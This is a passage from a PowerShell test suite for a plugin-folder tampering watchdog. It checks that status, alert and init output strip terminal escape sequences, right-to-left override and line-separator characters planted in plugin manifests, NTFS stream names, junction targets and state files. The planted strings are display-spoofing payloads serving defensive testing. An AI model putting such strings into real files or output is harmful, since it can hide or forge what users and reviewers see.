    [IO.File]::WriteAllText($uMktNonStr, '{"plugins":[{"name":{"k":"obj\u001b[8m\r\n\u202e\u2028\ud800v"},"source":"./plugins/s1\u001b[8m\u202e"},{"name":["arr\u001b[8m\r\n\u202e\u2028\ud800v"],"source":"./plugins/s2\u001b[8m\u202e"}]}', $qUtf8)
    $inv2c = & $newInv
    $inv2c.files['.claude-plugin/marketplace.json'] = @{ sha256 = 'a'; size = 10; attrs = ''; streams = '' }
    $inv2c.paths['.claude-plugin/marketplace.json'] = $uMktNonStr
    $sum2c = @((Get-Summary $inv2c 'on') | ForEach-Object { [string]$_ })
    $me2c = @($sum2c | Where-Object { $_ -like '  Marketplace entry: *' })
    Check 'Sanitize Get-Summary: Marketplace entry (non-string object/array name + string source)' ((& $scCleanRx $sum2c) -and ($me2c.Count -eq 2) -and ($me2c[0] -cmatch '^  Marketplace entry: \{"k":"obj[^"]*\?[^"]*v"\} -> \./plugins/s1\?\[8m\?$') -and ($me2c[1] -cmatch '^  Marketplace entry: \["arr[^"]*\?[^"]*v"\] -> \./plugins/s2\?\[8m\?$')) ((& $scShowUnsafe $sum2c) + ' || ' + ($me2c -join ' / '))

    # A2d. Marketplace entry: non-PSCustomObject primitive elements in plugins array do not crash or leak raw controls.
    $uMktPrim = Join-Path $scUnitDir 'mkt-prim.json'
    [IO.File]::WriteAllText($uMktPrim, '{"plugins":["prim\u001b[8m\r\n\u202e\u2028\ud800x",42]}', $qUtf8)
    $inv2d = & $newInv
    $inv2d.files['.claude-plugin/marketplace.json'] = @{ sha256 = 'a'; size = 10; attrs = ''; streams = '' }
    $inv2d.paths['.claude-plugin/marketplace.json'] = $uMktPrim
    $sum2d = @((Get-Summary $inv2d 'on') | ForEach-Object { [string]$_ })
    $me2d = @($sum2d | Where-Object { $_ -like '  Marketplace entry: *' })
    $badJson2d = @($sum2d | Where-Object { $_ -like '*not valid JSON*' })
    Check 'Sanitize Get-Summary: Marketplace entry (non-PSCustomObject primitive elements)' ((& $scCleanRx $sum2d) -and ($badJson2d.Count -eq 0) -and ($me2d.Count -eq 2) -and ($me2d[0].Contains('prim?[8m????')) -and ($me2d[1].Contains('42'))) ((& $scShowUnsafe $sum2d) + ' || ' + ($sum2d -join ' / '))

    # A2e. Marketplace entry: deeply nested source/name/array (8 levels deep) emits 0 stream-3 warnings and scrubs output.
    $uMktDepth8 = Join-Path $scUnitDir 'mkt-depth8.json'
    [IO.File]::WriteAllText($uMktDepth8, '{"plugins":[{"name":"d8\u001b[8m\u202en","source":{"tag":"s\u001b[8m\r\n\u202e\u2028\ud800t","l1":{"l2":{"l3":{"l4":{"l5":{"l6":{"l7":{"l8":"v\u001b[8m\u202e"}}}}}}}}},{"name":{"l1":{"l2":{"l3":{"l4":{"l5":{"l6":{"l7":{"l8":"k\u001b[8m"}}}}}}}},"source":"./p\u001b[8m\u202e"},[[[[[[[["arr\u001b[8m\u202e"]]]]]]]]]}', $qUtf8)
    $inv2e = & $newInv
    $inv2e.files['.claude-plugin/marketplace.json'] = @{ sha256 = 'a'; size = 10; attrs = ''; streams = '' }
    $inv2e.paths['.claude-plugin/marketplace.json'] = $uMktDepth8
    $all2e = @(Get-Summary $inv2e 'on' 3>&1)
    $warn2e = @($all2e | Where-Object { $_ -is [System.Management.Automation.WarningRecord] })
    $sum2e = @($all2e | Where-Object { $_ -isnot [System.Management.Automation.WarningRecord] } | ForEach-Object { $_ } | ForEach-Object { [string]$_ })
    $me2e = @($sum2e | Where-Object { $_ -like '  Marketplace entry: *' })
    Check 'Sanitize Get-Summary: Marketplace entry (8-level nested objects/arrays) emits 0 stream-3 warnings and scrubs output' (($warn2e.Count -eq 0) -and (& $scCleanRx $sum2e) -and ($me2e.Count -eq 3) -and $me2e[0].StartsWith('  Marketplace entry: d8?[8m?n -> ', [StringComparison]::Ordinal) -and ($me2e[0] -cmatch '"tag":"s[^"]*\?[^"]*t"') -and ($me2e[1] -cmatch ' -> \./p\?\[8m\?$')) ('warnings=' + $warn2e.Count + ' ' + ($warn2e -join '; ') + ' || ' + (& $scShowUnsafe $sum2e) + ' || ' + ($me2e -join ' / '))

    # A3-A7. Data streams, Hidden/system, Links, Not watched, Defender.
    $inv3 = & $newInv
    $inv3.files[('ads' + $scBad + '.txt')] = @{ sha256 = 'a'; size = 1; attrs = ''; streams = ('st' + $scBad + ':9') }
    $inv3.files[('hid' + $scBad + '.txt')] = @{ sha256 = 'b'; size = 1; attrs = ('hidden' + $scBad); streams = '' }
    $inv3.reparse[('lnk' + $scBad)] = ('C:\tgt' + $scBad + '\dir')
    [void]$inv3.ignored.Add(('ign' + $scBad + '.log'))
    $sum3 = @((Get-Summary $inv3 ('off' + $scBad)) | ForEach-Object { [string]$_ })
    $lnStreams = @($sum3 | Where-Object { $_ -like '  Data streams: *' })
    $lnHidden  = @($sum3 | Where-Object { $_ -like '  Hidden/system: *' })
    $lnLinks   = @($sum3 | Where-Object { $_ -like '  Links:        *' })
    $lnIgn     = @($sum3 | Where-Object { $_ -like '  Not watched:  *' })
    $lnDef     = @($sum3 | Where-Object { $_ -like '  Defender:     *' })
    Check 'Sanitize Get-Summary: Data streams scrubs file path and ADS name' ((& $scCleanRx $lnStreams) -and ($lnStreams.Count -eq 1) -and ($lnStreams[0] -ceq '  Data streams: ads?[8m?????.txt [st?[8m?????:9]')) ((& $scShowUnsafe $lnStreams) + ' || ' + ($lnStreams -join ' / '))
    Check 'Sanitize Get-Summary: Hidden/system scrubs file path and attrs' ((& $scCleanRx $lnHidden) -and ($lnHidden.Count -eq 1) -and ($lnHidden[0] -ceq '  Hidden/system: hid?[8m?????.txt [hidden?[8m?????]')) ((& $scShowUnsafe $lnHidden) + ' || ' + ($lnHidden -join ' / '))
    Check 'Sanitize Get-Summary: Links scrubs link path and reparse target' ((& $scCleanRx $lnLinks) -and ($lnLinks.Count -eq 1) -and ($lnLinks[0] -ceq '  Links:        lnk?[8m????? -> C:\tgt?[8m?????\dir')) ((& $scShowUnsafe $lnLinks) + ' || ' + ($lnLinks -join ' / '))
    Check 'Sanitize Get-Summary: Not watched scrubs ignored filename' ((& $scCleanRx $lnIgn) -and ($lnIgn.Count -eq 1) -and ($lnIgn[0] -ceq '  Not watched:  ign?[8m?????.log')) ((& $scShowUnsafe $lnIgn) + ' || ' + ($lnIgn -join ' / '))
    Check 'Sanitize Get-Summary: Defender scrubs defender status string' ((& $scCleanRx $lnDef) -and ($lnDef.Count -eq 1) -and ($lnDef[0] -ceq '  Defender:     real-time protection off?[8m?????')) ((& $scShowUnsafe $lnDef) + ' || ' + ($lnDef -join ' / '))
  }
}

# B1. In-process AST-extracted unit tests for Show-Status (capturing Write-Host via 6>&1).
& {
  # Keep $OnWindows = $false so unit test B1 does not query real host Task Scheduler.
  $OnWindows = $false
  $WatchdogVersion = '1.7.0'
  $Layout = 'root' + $scBad
  $PluginRel = 'plugins/tm' + $scBad
  $AlertPath = Join-Path $scUnitDir 'status-alert.json'
  [IO.File]::WriteAllText($AlertPath, '{"time":"2026-01-01 \u001b[8m\r\n\u202e\u2028t","method":"dry\u001b[8m\r\n\u202e\u2028m"}', $qUtf8)
  $fnNeed = @('Clean-Text', 'Get-Disp', 'Get-Count', 'Format-Findings', 'Read-Json', 'Show-Status')
  $fnLoaded = @{}
  foreach ($fn in @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true))) {
    if (($fnNeed -contains $fn.Name) -and (-not $fnLoaded.ContainsKey($fn.Name))) {
      Invoke-Expression $fn.Extent.Text
      $fnLoaded[$fn.Name] = $true
    }
  }
  $fnMissing = @($fnNeed | Where-Object { -not $fnLoaded.ContainsKey($_) })
  Check 'Sanitize unit: AST-extracted Show-Status dependencies loaded cleanly' ($fnMissing.Count -eq 0) ('missing: ' + ($fnMissing -join ', '))
  if ($fnMissing.Count -eq 0) {
    $synRes = @{
      root = ('C:\watch\root' + $scBad)
      files = 1
      top = 'OK'
      defender = ('off' + $scBad)
      ignored = @('ign' + $scBad + '.log')
      findings = @()
    }
    $synBase = [pscustomobject]@{
      accepted = ('2026-01-01 ' + $scBad)
      files = [pscustomobject]@{ 'a.txt' = [pscustomobject]@{ sha256 = 'a' } }
    }
    $stOut = @(Show-Status $synRes $synBase 6>&1 | ForEach-Object { [string]$_ })
    $stWatch  = @($stOut | Where-Object { $_ -like '  Watching:*' })
    $stLayout = @($stOut | Where-Object { $_ -like '  Layout:*' })
    $stKnown  = @($stOut | Where-Object { $_ -like '  Known-good:*' })
    $stDef    = @($stOut | Where-Object { $_ -like '  Defender:*' })
    $stIgn    = @($stOut | Where-Object { $_ -like '  Not watched:*' })
    $stLast   = @($stOut | Where-Object { $_ -like '  Last alert:*' })
    Check 'Sanitize Show-Status: Watching scrubs Res.root' ((& $scCleanRx $stWatch) -and ($stWatch.Count -eq 1) -and ($stWatch[0] -ceq '  Watching:     C:\watch\root?[8m?????')) ((& $scShowUnsafe $stWatch) + ' || ' + ($stWatch -join ' / '))
    Check 'Sanitize Show-Status: Layout scrubs Layout and PluginRel' ((& $scCleanRx $stLayout) -and ($stLayout.Count -eq 1) -and ($stLayout[0] -ceq '  Layout:       root?[8m????? (plugin at plugins\tm?[8m?????)')) ((& $scShowUnsafe $stLayout) + ' || ' + ($stLayout -join ' / '))
    Check 'Sanitize Show-Status: Known-good scrubs Baseline.accepted' ((& $scCleanRx $stKnown) -and ($stKnown.Count -eq 1) -and $stKnown[0].Contains(', accepted 2026-01-01 ?[8m?????')) ((& $scShowUnsafe $stKnown) + ' || ' + ($stKnown -join ' / '))
    Check 'Sanitize Show-Status: Defender scrubs Res.defender' ((& $scCleanRx $stDef) -and ($stDef.Count -eq 1) -and ($stDef[0] -ceq '  Defender:     real-time protection off?[8m?????')) ((& $scShowUnsafe $stDef) + ' || ' + ($stDef -join ' / '))
    Check 'Sanitize Show-Status: Not watched scrubs Res.ignored' ((& $scCleanRx $stIgn) -and ($stIgn.Count -eq 1) -and ($stIgn[0] -ceq '  Not watched:  ign?[8m?????.log')) ((& $scShowUnsafe $stIgn) + ' || ' + ($stIgn -join ' / '))
    Check 'Sanitize Show-Status: Last alert scrubs alert-state time and method' ((& $scCleanRx $stLast) -and ($stLast.Count -eq 1) -and ($stLast[0] -ceq '  Last alert:   2026-01-01 ?[8m????t by dry?[8m????m')) ((& $scShowUnsafe $stLast) + ' || ' + ($stLast -join ' / '))
    # Non-object truthy alert-state.json ("str" and [1,2]) must not emit a blank Last alert line.
    $badAlertLines = New-Object System.Collections.ArrayList
    foreach ($badJson in @('"str"', '[1,2]')) {
      [IO.File]::WriteAllText($AlertPath, $badJson, $qUtf8)
      $stBadOut = @(Show-Status $synRes $synBase 6>&1 | ForEach-Object { [string]$_ })
      foreach ($ln in @($stBadOut | Where-Object { $_ -like '  Last alert:*' })) {
        [void]$badAlertLines.Add($badJson + ' => [' + $ln + ']')
      }
    }
    Check 'Sanitize Show-Status: non-object truthy alert-state.json ("str" and [1,2]) omits Last alert line' ($badAlertLines.Count -eq 0) ($badAlertLines -join ' | ')
  }
}

# B2. In-process AST-extracted unit tests for Invoke-Alert and Send-Alert.
& {
  $OnWindows = $true
  $Utf8 = $qUtf8
  $DryRunAlert = $true
  $Remind = $false
  $RemindFloorMinutes = 10
  $Rank = @{ 'OK' = 0; 'LOW' = 1; 'MEDIUM' = 2; 'HIGH' = 3 }
  $AlertPath = Join-Path $scUnitDir 'invoke-alert-state.json'
  $LogPath = Join-Path $scUnitDir ('wd' + $scBad + '.log')
  $fnNeed = @('Clean-Text', 'Format-Line', 'Get-StringSha', 'Get-Disp', 'Get-ShortPath', 'Read-Json', 'Save-Json', 'Get-Now', 'Send-Alert', 'Invoke-Alert')
  $fnLoaded = @{}
  foreach ($fn in @($wdAst.FindAll({ param($n) $n -is [System.Management.Automation.Language.FunctionDefinitionAst] }, $true))) {
    if (($fnNeed -contains $fn.Name) -and (-not $fnLoaded.ContainsKey($fn.Name))) {
      Invoke-Expression $fn.Extent.Text
      $fnLoaded[$fn.Name] = $true
    }
  }
  $fnMissing = @($fnNeed | Where-Object { -not $fnLoaded.ContainsKey($_) })
  Check 'Sanitize unit: AST-extracted Invoke-Alert and Send-Alert loaded cleanly' ($fnMissing.Count -eq 0) ('missing: ' + ($fnMissing -join ', '))
  if ($fnMissing.Count -eq 0) {
    # Test Send-Alert directly with a raw-capturing mock Write-Log (no Clean-Text inside mock).
    $rawLog = New-Object System.Collections.ArrayList
    function Write-Log([string[]]$Lines) { foreach ($l in @($Lines)) { [void]$rawLog.Add([string]$l) } }
    $script:PosixNoted = $true
    function Test-PosixRename { return $false }
    $null = Send-Alert ('ttl' + $scBad) ('body' + $scBad + ' <tag>&"''') ('ftr' + $scBad) -Sticky
    $saLines = @($rawLog)
    $saClean = (& $scCleanRx $saLines)
    $saExpected = ($saLines.Count -eq 1) -and $saLines[0].Contains('ttl?[8m????? | body?[8m????? <tag>&"'' | ftr?[8m?????')
    Check 'Sanitize Send-Alert: scrubs Title, Body, Footer before toast XML or balloon fallback' ($saClean -and $saExpected) ((& $scShowUnsafe $saLines) + ' || ' + ($saLines -join ' / '))
    # Confirm the sanitized fields construct a valid XML 1.0 toast document via XmlDocument.LoadXml.
    $xmlOk = $false; $xmlErr = ''
    if ($saLines.Count -eq 1 -and $saLines[0] -match 'alert \([^)]+\): (.*) \| (.*) \| (.*)$') {
      $xt = $Matches[1]; $xb = $Matches[2]; $xf = $Matches[3]
      $toastXml = '<toast><visual><binding template="ToastGeneric"><text>' + [Security.SecurityElement]::Escape($xt) +
                  '</text><text>' + [Security.SecurityElement]::Escape($xb) + '</text><text>' + [Security.SecurityElement]::Escape($xf) +
                  '</text></binding></visual></toast>'
      try {
        $xdoc = New-Object System.Xml.XmlDocument
        $xdoc.LoadXml($toastXml)
        $nodes = @($xdoc.SelectNodes('//text') | ForEach-Object { $_.InnerText })
        $xmlOk = ($nodes.Count -eq 3) -and (& $scCleanRx $nodes) -and $nodes[1].Contains('<tag>&"''')
      } catch { $xmlErr = $_.Exception.Message }
    }
    Check 'Sanitize Send-Alert: scrubbed fields parse cleanly as XML 1.0 toast payload' $xmlOk ($xmlErr + ' || ' + ($saLines -join ' / '))

    # Test Invoke-Alert with a raw-capturing mock Send-Alert (proving Invoke-Alert scrubs Path, Why, leaf root, and LogPath).
    $capAlert = $null
    function Send-Alert([string]$Title, [string]$Body, [string]$Footer, [switch]$Sticky) {
      $script:capAlert = [pscustomobject]@{ Title = $Title; Body = $Body; Footer = $Footer; Sticky = [bool]$Sticky }
      return 'dry run'
    }
    $iaRes = @{
      root = ('C:\watch\leaf' + $scBad)
      top = 'HIGH'
      findings = @(
        [pscustomobject]@{ Sev = 'HIGH'; What = 'streams'; Path = ('dir/file' + $scBad + '.txt:ads' + $scBad); Why = 'ads changed'; Details = @() },
        [pscustomobject]@{ Sev = 'HIGH'; What = 'defender'; Path = ''; Why = ('why' + $scBad + 'bad'); Details = @() }
      )
    }
    $null = Invoke-Alert $iaRes
    $iaArr = $(if ($script:capAlert) { @($script:capAlert.Title, $script:capAlert.Body, $script:capAlert.Footer) } else { @() })
    $iaClean = ($null -ne $script:capAlert) -and (& $scCleanRx $iaArr)
    $iaTitleOk = ($null -ne $script:capAlert) -and ($script:capAlert.Title -ceq 'trailmark-watchdog: HIGH in leaf?[8m?????')
    $iaBodyOk  = ($null -ne $script:capAlert) -and $script:capAlert.Body.Contains('file?[8m?????.txt:ads?[8m?????') -and $script:capAlert.Body.Contains('why?[8m?????bad')
    $iaFootOk  = ($null -ne $script:capAlert) -and $script:capAlert.Footer.StartsWith('Details: ', [StringComparison]::Ordinal) -and $script:capAlert.Footer.Contains('wd?[8m?????.log')
    Check 'Sanitize Invoke-Alert: scrubs folder leaf, finding Path (ADS), finding Why, and Footer' ($iaClean -and $iaTitleOk -and $iaBodyOk -and $iaFootOk) ((& $scShowUnsafe $iaArr) + ' || ' + ($iaArr -join ' || '))
  }
}

# C. End-to-end subprocess tests (PS 5.1 Run-WdRaw AND PS 7 UTF-8 pwsh) on real NTFS folder/ADS/ignored/junction + tampered marketplace/baseline/alert-state.
$scRoot      = Join-Path $scDir ('watch' + $scRlo + $scLsep + 'root')
$scState51   = Join-Path $scDir 'state-ps51'
$scState7    = Join-Path $scDir 'state-pwsh'
$scClaude    = Join-Path $scDir 'claude'
$scAgy       = Join-Path $scDir 'missing-agy'
$scJuncTgt   = Join-Path $scDir ('jtarget' + $scRlo + $scLsep + 'dir')
$scJunc      = Join-Path $scRoot 'badlink'
New-Q256Root $scRoot
New-Item -ItemType Directory -Path (Join-Path $scClaude 'plugins\cache') -Force | Out-Null
New-Item -ItemType Directory -Path $scJuncTgt -Force | Out-Null
Set-Content -LiteralPath (Join-Path $scJuncTgt 'inside.txt') -Value 'ok'
[void]$script:q256Links.Add($scJunc)
try {
  # C1. Tamper marketplace.json with ESC [8m, ESC [1A ESC [2K, U+202E, U+2028 in string name/source, nested object source, and primitive entry.
  $scMktPath = Join-Path $scRoot '.claude-plugin\marketplace.json'
  $scMktJson = '{"name":"test","plugins":[{"name":"m1\u001b[8m\u001b[1A\u001b[2K\u202e\u2028a","source":"./plugins/trailmark\u001b[8m\u202e\u2028b"},{"name":"m2\u001b[8m\u202e\u2028c","source":{"source":"local\u202e","l1":{"l2":{"leaf":"deep\u001b[8m\u202e\u2028d"}}}},"prim\u001b[8m\u202e\u2028e"]}'
  [IO.File]::WriteAllText($scMktPath, $scMktJson, $qUtf8)

  # C2. Real NTFS file with U+202E + U+2028 Alternate Data Stream.
  $scAdsFile = Join-Path $scRoot 'ads-target.txt'
  Set-Content -LiteralPath $scAdsFile -Value 'plain'
  $scAdsName = 's' + $scRlo + $scLsep + 'x'
  Set-Content -LiteralPath $scAdsFile -Stream $scAdsName -Value 'ads-payload'
  $scHasRealAds = @(Get-Item -LiteralPath $scAdsFile -Stream * -Force | Where-Object { $_.Stream -ceq $scAdsName }).Count -eq 1
  Check 'Sanitize E2E setup: NTFS U+202E+U+2028 alternate data stream created on disk' $scHasRealAds ''

  # C3. Real ignored .log file with U+202E + U+2028 in filename.
  $scIgnFile = Join-Path $scRoot ('ign' + $scRlo + $scLsep + 'test.log')
  Set-Content -LiteralPath $scIgnFile -Value 'ignored log'

  # C4. Real directory junction whose target path contains U+202E + U+2028.
  New-Item -ItemType Junction -Path $scJunc -Target $scJuncTgt | Out-Null

  # C5. Run -Init under PS 5.1 (Run-WdRaw) - raw ESC passes through PS 5.1 stdout if unpatched.
  $rScInit51 = Run-WdRaw @('-Init', '-Root', $scRoot, '-Yes', '-StateDir', $scState51, '-ClaudeDir', $scClaude, '-AntigravityDir', $scAgy, '-NoDefender', '-DryRunAlert')
  $scInit51Lines = @($rScInit51.Out -split "`r?`n")
  $scInit51Clean = (& $scCleanRx $scInit51Lines)
  Check 'Sanitize E2E (PS 5.1 -Init): zero raw ESC/bidi/line-sep and scrubbed Marketplace/ADS/Links/Not-watched/watching output' (
    ($rScInit51.Code -eq 0) -and $scInit51Clean -and
    ($rScInit51.Out -cmatch 'watching [^\r\n]*watch\?\?root') -and
    $rScInit51.Out.Contains('Marketplace entry: m1?[8m?[1A?[2K??a -> ./plugins/trailmark?[8m??b') -and
    ($rScInit51.Out -cmatch 'Marketplace entry: m2\?\[8m\?\?c -> [^\r\n]*"source":"local\?"[^\r\n]*"leaf":"deep[^"]*\?[^"]*d"') -and
    ($rScInit51.Out -cmatch 'Marketplace entry: [^\r\n]*prim\?\[8m\?\?e') -and
    ($rScInit51.Out -cmatch 'Data streams: [^\r\n]*ads-target\.txt \[s\?\?x:') -and
    ($rScInit51.Out -cmatch 'Links:        [^\r\n]*badlink -> [^\r\n]*jtarget\?\?dir') -and
    ($rScInit51.Out -cmatch 'Not watched:  [^\r\n]*ign\?\?test\.log')
  ) ('exit=' + $rScInit51.Code + ' unsafe=' + (& $scShowUnsafe $scInit51Lines) + ' || ' + $rScInit51.Out)

  # C6. Run -Init under PS 7 UTF-8 (pwsh) - raw U+202E/U+2028 pass through UTF-8 stdout if unpatched!
  $scPwsh = Get-Command pwsh -ErrorAction SilentlyContinue
  if ($scPwsh) {
    $pwInitOut = & $scPwsh.Source -NoProfile -ExecutionPolicy Bypass -File $wd -Init -Root $scRoot -Yes -StateDir $scState7 -ClaudeDir $scClaude -AntigravityDir $scAgy -NoDefender -DryRunAlert 2>&1 | ForEach-Object { [string]$_ }
    $pwInitCode = $LASTEXITCODE
    $pwInitText = $pwInitOut -join "`n"
    $pwInitClean = (& $scCleanRx $pwInitOut)
    Check 'Sanitize E2E (PS 7 UTF-8 -Init): zero raw U+202E/U+2028/ESC in watching, Marketplace, ADS, Links, and Not watched' (
      ($pwInitCode -eq 0) -and $pwInitClean -and
      ($pwInitText -cmatch 'watching [^\r\n]*watch\?\?root') -and
      $pwInitText.Contains('Marketplace entry: m1?[8m?[1A?[2K??a -> ./plugins/trailmark?[8m??b') -and
      ($pwInitText -cmatch 'Marketplace entry: m2\?\[8m\?\?c -> [^\r\n]*"source":"local\?"[^\r\n]*"leaf":"deep[^"]*\?[^"]*d"') -and
      ($pwInitText -cmatch 'Marketplace entry: [^\r\n]*prim\?\[8m\?\?e') -and
      ($pwInitText -cmatch 'Data streams: [^\r\n]*ads-target\.txt \[s\?\?x:') -and
      ($pwInitText -cmatch 'Links:        [^\r\n]*badlink -> [^\r\n]*jtarget\?\?dir') -and
      ($pwInitText -cmatch 'Not watched:  [^\r\n]*ign\?\?test\.log')
    ) ('exit=' + $pwInitCode + ' unsafe=' + (& $scShowUnsafe $pwInitOut) + ' || ' + $pwInitText)
  }

  # C7. Tamper baseline.json accepted field + alert-state.json time/method, then check -Status and -Accept under PS 5.1 and PS 7 UTF-8.
  $tamperState = {
    param([string]$StDir)
    $bp = Join-Path $StDir 'baseline.json'
    $bo = [IO.File]::ReadAllText($bp) | ConvertFrom-Json
    $bo.accepted = '2026-01-01 ' + $scEsc + '[8m' + $scRlo + $scLsep + 'acc'
    [IO.File]::WriteAllText($bp, ($bo | ConvertTo-Json -Depth 20), $qUtf8)
    $ap = Join-Path $StDir 'alert-state.json'
    [IO.File]::WriteAllText($ap, '{"digest":"0","time":"2026-01-01 \u001b[8m\u202e\u2028tm","method":"dry\u001b[8m\u202e\u2028md","remindTime":""}', $qUtf8)
  }
  & $tamperState $scState51
  $rScSt51 = Run-WdRaw @('-Status', '-StateDir', $scState51, '-ClaudeDir', $scClaude, '-AntigravityDir', $scAgy, '-NoDefender')
  $scSt51Lines = @($rScSt51.Out -split "`r?`n")
  Check 'Sanitize E2E (PS 5.1 -Status): scrubs Watching, Known-good accepted, Not watched, and Last alert' (
    (@(0, 1) -contains $rScSt51.Code) -and (& $scCleanRx $scSt51Lines) -and
    ($rScSt51.Out -cmatch 'Watching:[^\r\n]*watch\?\?root') -and
    ($rScSt51.Out -cmatch 'Known-good:[^\r\n]*accepted 2026-01-01 \?\[8m\?\?acc') -and
    ($rScSt51.Out -cmatch 'Not watched:[^\r\n]*ign\?\?test\.log') -and
    ($rScSt51.Out -cmatch 'Last alert:[^\r\n]*2026-01-01 \?\[8m\?\?tm by dry\?\[8m\?\?md')
  ) ('exit=' + $rScSt51.Code + ' unsafe=' + (& $scShowUnsafe $scSt51Lines) + ' || ' + $rScSt51.Out)

  $rScAcc51 = Run-WdRaw @('-Accept', '-Yes', '-StateDir', $scState51, '-ClaudeDir', $scClaude, '-AntigravityDir', $scAgy, '-NoDefender', '-DryRunAlert')
  $scAcc51Lines = @($rScAcc51.Out -split "`r?`n")
  Check 'Sanitize E2E (PS 5.1 -Accept, no changes): scrubs watching root and Baseline.accepted' (
    ($rScAcc51.Code -eq 0) -and (& $scCleanRx $scAcc51Lines) -and
    ($rScAcc51.Out -cmatch 'watching [^\r\n]*watch\?\?root') -and
    $rScAcc51.Out.Contains('Nothing changed since the known-good list was recorded (2026-01-01 ?[8m??acc).')
  ) ('exit=' + $rScAcc51.Code + ' unsafe=' + (& $scShowUnsafe $scAcc51Lines) + ' || ' + $rScAcc51.Out)

  if ($scPwsh) {
    & $tamperState $scState7
    $pwStOut = & $scPwsh.Source -NoProfile -ExecutionPolicy Bypass -File $wd -Status -StateDir $scState7 -ClaudeDir $scClaude -AntigravityDir $scAgy -NoDefender 2>&1 | ForEach-Object { [string]$_ }
    $pwStCode = $LASTEXITCODE
    $pwStText = $pwStOut -join "`n"
    Check 'Sanitize E2E (PS 7 UTF-8 -Status): zero raw U+202E/U+2028/ESC in Watching, Known-good, Not watched, and Last alert' (
      (@(0, 1) -contains $pwStCode) -and (& $scCleanRx $pwStOut) -and
      ($pwStText -cmatch 'Watching:[^\r\n]*watch\?\?root') -and
      ($pwStText -cmatch 'Known-good:[^\r\n]*accepted 2026-01-01 \?\[8m\?\?acc') -and
      ($pwStText -cmatch 'Not watched:[^\r\n]*ign\?\?test\.log') -and
      ($pwStText -cmatch 'Last alert:[^\r\n]*2026-01-01 \?\[8m\?\?tm by dry\?\[8m\?\?md')
    ) ('exit=' + $pwStCode + ' unsafe=' + (& $scShowUnsafe $pwStOut) + ' || ' + $pwStText)

    $pwAccOut = & $scPwsh.Source -NoProfile -ExecutionPolicy Bypass -File $wd -Accept -Yes -StateDir $scState7 -ClaudeDir $scClaude -AntigravityDir $scAgy -NoDefender -DryRunAlert 2>&1 | ForEach-Object { [string]$_ }
    $pwAccCode = $LASTEXITCODE
    $pwAccText = $pwAccOut -join "`n"
    Check 'Sanitize E2E (PS 7 UTF-8 -Accept, no changes): zero raw U+202E/U+2028/ESC in watching root and Baseline.accepted' (
      ($pwAccCode -eq 0) -and (& $scCleanRx $pwAccOut) -and
      ($pwAccText -cmatch 'watching [^\r\n]*watch\?\?root') -and
      $pwAccText.Contains('Nothing changed since the known-good list was recorded (2026-01-01 ?[8m??acc).')
    ) ('exit=' + $pwAccCode + ' unsafe=' + (& $scShowUnsafe $pwAccOut) + ' || ' + $pwAccText)
  }

  # C8. With a real file change, -Accept prints "Changes since <accepted>:" (L2786) scrubbed.
  Set-Content -LiteralPath (Join-Path $scRoot 'change-trigger.txt') -Value 'changed'
  $rScAccChg51 = Run-WdRaw @('-Accept', '-Yes', '-StateDir', $scState51, '-ClaudeDir', $scClaude, '-AntigravityDir', $scAgy, '-NoDefender', '-DryRunAlert')
  $scAccChg51Lines = @($rScAccChg51.Out -split "`r?`n")
  Check 'Sanitize E2E (PS 5.1 -Accept, with changes): scrubs watching root and Changes since Baseline.accepted' (
    ($rScAccChg51.Code -eq 0) -and (& $scCleanRx $scAccChg51Lines) -and
    ($rScAccChg51.Out -cmatch 'watching [^\r\n]*watch\?\?root') -and
    $rScAccChg51.Out.Contains('Changes since 2026-01-01 ?[8m??acc:')
  ) ('exit=' + $rScAccChg51.Code + ' unsafe=' + (& $scShowUnsafe $scAccChg51Lines) + ' || ' + $rScAccChg51.Out)
} finally {
  Remove-SafeJunction $scJunc
}

Step 'PowerShell 7'
$pwsh = Get-Command pwsh -ErrorAction SilentlyContinue
if ($pwsh) {
  $out = & $pwsh.Source -NoProfile -ExecutionPolicy Bypass -File $wd -Status -StateDir $state -ClaudeDir $claudeTest -AntigravityDir $agyTest -NoDefender 2>&1 | ForEach-Object { [string]$_ }
  $code = $LASTEXITCODE
  # Exit 0 with nothing to report, 1 with findings; either way the full
  # status must print. (The check used to need findings, which only came
  # from reading your real settings by mistake.)
  Check '-Status works under PowerShell 7' ((@(0, 1) -contains $code) -and (($out -join "`n") -match 'Scanned now:\s+\d+ files, result \w+')) ('exit ' + $code + ' / ' + ($out -join ' '))
} else { Info 'PowerShell 7' 'pwsh not found on PATH, skipped' }

Step 'Your installed watchdog (read only)'
$realState = Join-Path $env:LOCALAPPDATA 'trailmark-watchdog'
$task = Get-ScheduledTask -TaskName 'trailmark-watchdog' -ErrorAction SilentlyContinue
if ($task) {
  $ti = Get-ScheduledTaskInfo -TaskName 'trailmark-watchdog'
  Info 'task' ([string]$task.State + ', last run ' + $ti.LastRunTime + ' (result ' + $ti.LastTaskResult + '), next run ' + $ti.NextRunTime)
  $rt = Get-ScheduledTask -TaskName 'trailmark-watchdog-reminder' -ErrorAction SilentlyContinue
  if ($rt) {
    $rti = Get-ScheduledTaskInfo -TaskName 'trailmark-watchdog-reminder'
    $kinds = @($rt.Triggers | ForEach-Object { $_.CimClass.CimClassName -replace '^MSFT_Task', '' -replace 'Trigger$', '' }) -join ', '
    Info 'reminder task' ([string]$rt.State + ', triggers: ' + $kinds + ', last run ' + $rti.LastRunTime + ' (result ' + $rti.LastTaskResult + ')')
  } else { Info 'reminder task' 'not installed (run install-trailmark-watchdog.cmd again)' }
  $ls = Join-Path $realState 'last-scan.json'
  if (Test-Path -LiteralPath $ls) {
    $real = [IO.File]::ReadAllText($ls) | ConvertFrom-Json
    $age = [int]((Get-Date) - (Get-Item -LiteralPath $ls).LastWriteTime).TotalMinutes
    Check 'installed watchdog scanned in the last 20 minutes' ($age -le 20) ('last scan ' + $age + ' minutes ago')
    Info 'last real scan' ($real.time + ': ' + $real.top + ', ' + $real.files + ' files, watching ' + $real.root)
  } else { Check 'installed watchdog has scanned' $false 'no last-scan.json yet' }
} else { Info 'task' 'not installed yet (run install-trailmark-watchdog.cmd)' }

Step 'Clean up'
if (Test-Path -LiteralPath $junction) { try { [IO.Directory]::Delete($junction, $false) } catch { } }
Check 'junction removed without touching what it pointed at' ((-not (Test-Path -LiteralPath $junction)) -and (Test-Path -LiteralPath (Join-Path $target 'f.txt'))) $target
Remove-TestFolder
Check 'test folder removed' (-not (Test-Path -LiteralPath $base)) $base

Write-Host ''
Write-Host ('Result: ' + $script:pass + ' passed, ' + $script:fail + ' failed')
try { Stop-Transcript | Out-Null } catch { }
Write-Host ''
